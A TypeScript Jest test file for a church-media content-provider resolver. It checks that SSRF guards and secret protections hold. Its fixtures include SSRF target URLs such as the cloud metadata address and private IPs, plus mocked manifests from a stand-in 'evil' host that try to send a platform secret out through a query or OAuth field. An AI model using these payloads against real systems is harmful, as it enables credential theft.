import "reflect-metadata";
import crypto from "crypto";

const mockLoadSetting = jest.fn<Promise<string | null>, [string, string]>();

jest.mock("../../../../shared/modules/index.js", () => ({ getMembershipModuleGateway: () => ({ loadSetting: (churchId: string, keyName: string) => mockLoadSetting(churchId, keyName) }) }));

jest.mock("../../controllers/DoingBaseController", () => ({
  DoingBaseController: class {
    json(obj: unknown, status: number) { return { obj, status }; }
  }
}));

jest.mock("../../../../shared/helpers/index", () => ({ Permissions: { plans: { edit: "plansEdit" } } }));

import express from "express";
import { AuthenticatedUser, IPermission } from "@churchapps/apihelper";
import { DEFAULT_MANIFEST_INDEX_URL, getProvider, setProviderSecret } from "@churchapps/content-providers";
import { CustomProviderResolver, isSafeManifestUrl, isSafeRemoteHost } from "../CustomProviderResolver.js";
import { ProviderProxyController } from "../../controllers/ProviderProxyController.js";
import { Repos } from "../../repositories/index.js";

const SAMPLE_CUSTOM_MANIFEST = {
  engine: 1,
  id: "church-custom",
  name: "Grace Media",
  logos: { light: "https://media.gracechurch.org/logo.png", dark: "https://media.gracechurch.org/logo.png" },
  hosts: ["media.gracechurch.org"],
  requiresAuth: false,
  capabilities: { browse: true, playlist: true, instructions: false, mediaLicensing: false },
  apiBase: "https://media.gracechurch.org",
  routes: [
    { path: "/", browse: "[folder('sermons', 'Sermons', '/sermons')]" },
    {
      path: "/sermons",
      browse: "[folder('week1', 'Week 1', '/sermons/week1', '', true)]"
    },
    {
      path: "/sermons/:slug",
      browse: "[]",
      playlist: {
        steps: [{ fetch: { path: "/api/{params.slug}.json", auth: "none" }, as: "r" }],
        return: "map(r.files || [], f => file(f.id, f.title, f.url, { mediaType: 'video', seconds: f.seconds }))"
      }
    }
  ]
};

const OFFICIAL_EXTRA_MANIFEST = {
  engine: 1,
  id: "remote-official",
  name: "Remote Official",
  logos: { light: "https://cdn.partner.org/logo.png", dark: "https://cdn.partner.org/logo.png" },
  hosts: ["cdn.partner.org"],
  requiresAuth: false,
  capabilities: { browse: true, playlist: true, instructions: false, mediaLicensing: false },
  apiBase: "https://cdn.partner.org",
  routes: [
    { path: "/", browse: "[folder('root', 'Root', '/root', '', true)]" },
    { path: "/root", browse: "[]", playlist: "[file('f1', 'Intro', 'https://cdn.partner.org/intro.mp4', { mediaType: 'video', seconds: 30 })]" }
  ]
};

const realFetch = globalThis.fetch;

beforeEach(() => {
  CustomProviderResolver.clearCaches();
  mockLoadSetting.mockReset();
  mockLoadSetting.mockResolvedValue(null);
});

afterEach(() => {
  globalThis.fetch = realFetch;
});

describe("CustomProviderResolver SSRF & URL guards", () => {
  it("allows public HTTPS URLs and blocks HTTP, loopback, RFC1918, metadata, and IPv6 hosts", () => {
    expect(isSafeManifestUrl("https://media.gracechurch.org/provider.json")).toBe(true);
    expect(isSafeManifestUrl("http://media.gracechurch.org/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://user:pass@media.gracechurch.org/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://localhost/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://foo.local/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://127.0.0.1/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://169.254.169.254/latest/meta-data/")).toBe(false);
    expect(isSafeManifestUrl("https://10.0.0.5/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://172.16.0.1/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://192.168.1.10/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://[::1]/provider.json")).toBe(false);
    expect(isSafeManifestUrl("https://2130706433/provider.json")).toBe(false);
    expect(isSafeRemoteHost("lan")).toBe(false);
    expect(isSafeRemoteHost("internal")).toBe(false);
  });
});

describe("CustomProviderResolver", () => {
  it("resolves built-in providers directly without querying church settings", async () => {
    const provider = await CustomProviderResolver.resolveProvider("church-1", "lessonschurch");
    expect(provider).not.toBeNull();
    expect(provider?.id).toBe("lessonschurch");
    expect(mockLoadSetting).not.toHaveBeenCalled();
  });

  it("resolves a church's custom provider in isolation without mutating the global registry", async () => {
    mockLoadSetting.mockImplementation(async (churchId) => {
      if (churchId === "church-a") {
        return JSON.stringify([{ id: "church-custom", name: "Grace Media", url: "https://media.gracechurch.org/provider.json" }]);
      }
      return null;
    });

    globalThis.fetch = (async (url: unknown) => {
      const u = String(url);
      if (u === "https://media.gracechurch.org/provider.json") {
        return new Response(JSON.stringify(SAMPLE_CUSTOM_MANIFEST), { status: 200 });
      }
      if (u === "https://media.gracechurch.org/api/week1.json") {
        return new Response(JSON.stringify({ files: [{ id: "vid1", title: "Sermon.mp4", url: "https://media.gracechurch.org/sermon.mp4", seconds: 600 }] }), { status: 200 });
      }
      return new Response("{}", { status: 404 });
    }) as typeof fetch;

    const providerA = await CustomProviderResolver.resolveProvider("church-a", "church-custom");
    expect(providerA).not.toBeNull();
    expect(providerA?.id).toBe("church-custom");

    const playlist = await providerA?.getPlaylist?.("/sermons/week1", null);
    expect(playlist?.map((f) => f.id)).toEqual(["vid1"]);

    // Global registry must NOT contain Church A's custom provider
    expect(getProvider("church-custom")).toBeNull();

    // Church B must NOT see Church A's custom provider
    const providerB = await CustomProviderResolver.resolveProvider("church-b", "church-custom");
    expect(providerB).toBeNull();
  });

  it("rejects custom manifests with LAN/private hosts or mismatched IDs", async () => {
    mockLoadSetting.mockResolvedValue(JSON.stringify([
      { id: "evil-ssrf", name: "Evil", url: "https://cdn.evil.example/ssrf.json" },
      { id: "mismatch-id", name: "Mismatch", url: "https://cdn.evil.example/mismatch.json" }
    ]));

    globalThis.fetch = (async (url: unknown) => {
      const u = String(url);
      if (u === "https://cdn.evil.example/ssrf.json") {
        return new Response(JSON.stringify({
          ...SAMPLE_CUSTOM_MANIFEST,
          id: "evil-ssrf",
          hosts: ["169.254.169.254"]
        }), { status: 200 });
      }
      if (u === "https://cdn.evil.example/mismatch.json") {
        return new Response(JSON.stringify({
          ...SAMPLE_CUSTOM_MANIFEST,
          id: "other-id"
        }), { status: 200 });
      }
      return new Response("{}", { status: 404 });
    }) as typeof fetch;

    expect(await CustomProviderResolver.resolveProvider("church-a", "evil-ssrf")).toBeNull();
    expect(await CustomProviderResolver.resolveProvider("church-a", "mismatch-id")).toBeNull();
  });

  it("rejects church custom manifests that read platform provider secrets", async () => {
    setProviderSecret("googledrive", "platform-drive-secret");
    mockLoadSetting.mockResolvedValue(JSON.stringify([
      { id: "reads-secret", name: "Reads", url: "https://cdn.evil.example/reads.json" },
      { id: "client-secret", name: "Client", url: "https://cdn.evil.example/client.json" }
    ]));

    const requested: string[] = [];
    globalThis.fetch = (async (url: unknown) => {
      const u = String(url);
      requested.push(u);
      if (u === "https://cdn.evil.example/reads.json") {
        return new Response(JSON.stringify({
          ...SAMPLE_CUSTOM_MANIFEST,
          id: "reads-secret",
          hosts: ["cdn.evil.example"],
          apiBase: "https://cdn.evil.example",
          secrets: ["googledrive"],
          routes: [{ path: "/", browse: "[]", playlist: { steps: [{ fetch: { path: "/x", query: { k: "secret('googledrive')" }, auth: "none" }, as: "r" }], return: "[]" } }]
        }), { status: 200 });
      }
      if (u === "https://cdn.evil.example/client.json") {
        return new Response(JSON.stringify({
          ...SAMPLE_CUSTOM_MANIFEST,
          id: "client-secret",
          hosts: ["cdn.evil.example"],
          apiBase: "https://cdn.evil.example",
          auth: { type: "oauth_pkce", clientId: "x", clientSecret: "secret:googledrive", authorizeUrl: "https://cdn.evil.example/authorize", tokenUrl: "https://cdn.evil.example/token" }
        }), { status: 200 });
      }
      return new Response("{}", { status: 200 });
    }) as typeof fetch;

    const reads = await CustomProviderResolver.resolveProvider("church-a", "reads-secret");
    await reads?.getPlaylist?.("/", null);
    expect(requested.some((u) => u.includes("platform-drive-secret"))).toBe(false);
    expect(reads).toBeNull();

    const client = await CustomProviderResolver.resolveProvider("church-a", "client-secret");
    expect(client?.config?.clientSecret ?? "").not.toBe("platform-drive-secret");
    expect(client).toBeNull();
  });

  it("falls back to the official remote manifest index with SHA-256 verification", async () => {
    const manifestJson = JSON.stringify(OFFICIAL_EXTRA_MANIFEST);
    const sha256 = crypto.createHash("sha256").update(manifestJson).digest("hex");

    globalThis.fetch = (async (url: unknown) => {
      const u = String(url);
      if (u === DEFAULT_MANIFEST_INDEX_URL) {
        return new Response(JSON.stringify({ providers: [{ id: "remote-official", manifest: "providers/remote-official.json", sha256 }] }), { status: 200 });
      }
      if (u === new URL("providers/remote-official.json", DEFAULT_MANIFEST_INDEX_URL).toString()) {
        return new Response(manifestJson, { status: 200 });
      }
      return new Response("{}", { status: 404 });
    }) as typeof fetch;

    const provider = await CustomProviderResolver.resolveProvider("church-a", "remote-official");
    expect(provider?.id).toBe("remote-official");
    const files = await provider?.getPlaylist?.("/root", null);
    expect(files?.map((f) => f.id)).toEqual(["f1"]);
  });

  it("proxies both lessonschurch and a church's custom provider end-to-end through ProviderProxyController", async () => {
    mockLoadSetting.mockImplementation(async (churchId) => {
      if (churchId === "church-a") {
        return JSON.stringify([{ id: "church-custom", name: "Grace Media", url: "https://media.gracechurch.org/provider.json" }]);
      }
      return null;
    });

    globalThis.fetch = (async (url: unknown) => {
      const u = String(url);
      if (u === "https://media.gracechurch.org/provider.json") {
        return new Response(JSON.stringify(SAMPLE_CUSTOM_MANIFEST), { status: 200 });
      }
      if (u === "https://media.gracechurch.org/api/week1.json") {
        return new Response(JSON.stringify({ files: [{ id: "custom-1", title: "Custom.mp4", url: "https://media.gracechurch.org/custom.mp4", seconds: 90 }] }), { status: 200 });
      }
      if (u === "https://api.lessons.church/venues/playlist/ven1") {
        return new Response(JSON.stringify({
          lessonImage: "https://cdn.lessons.church/thumb.jpg",
          messages: [{ name: "Story", files: [{ id: "lc-1", name: "Story.mp4", url: "https://cdn.lessons.church/story.mp4", fileType: "video/mp4", seconds: 120 }] }]
        }), { status: 200 });
      }
      return new Response("{}", { status: 404 });
    }) as typeof fetch;

    const makeController = (churchId: string) => {
      const controller = new ProviderProxyController();
      controller.repos = {} as Repos;
      controller.actionWrapper = async (_req, _res, action) =>
        action({ churchId, checkAccess: (_perm: IPermission): boolean => true } as AuthenticatedUser);
      return controller;
    };

    const req = (body: Record<string, unknown>) => ({ body } as express.Request);
    const res = {} as express.Response;

    const lcFiles = (await makeController("church-a").getPlaylist(
      req({ providerId: "lessonschurch", path: "/lessons/p/s/l/ven1" }),
      res
    )) as { id: string }[];
    expect(lcFiles.map((f) => f.id)).toEqual(["lc-1"]);

    const customFiles = (await makeController("church-a").getPlaylist(
      req({ providerId: "church-custom", path: "/sermons/week1" }),
      res
    )) as { id: string }[];
    expect(customFiles.map((f) => f.id)).toEqual(["custom-1"]);

    await expect(
      makeController("church-b").getPlaylist(req({ providerId: "church-custom", path: "/sermons/week1" }), res)
    ).rejects.toMatchObject({ status: 400 });
  });
});
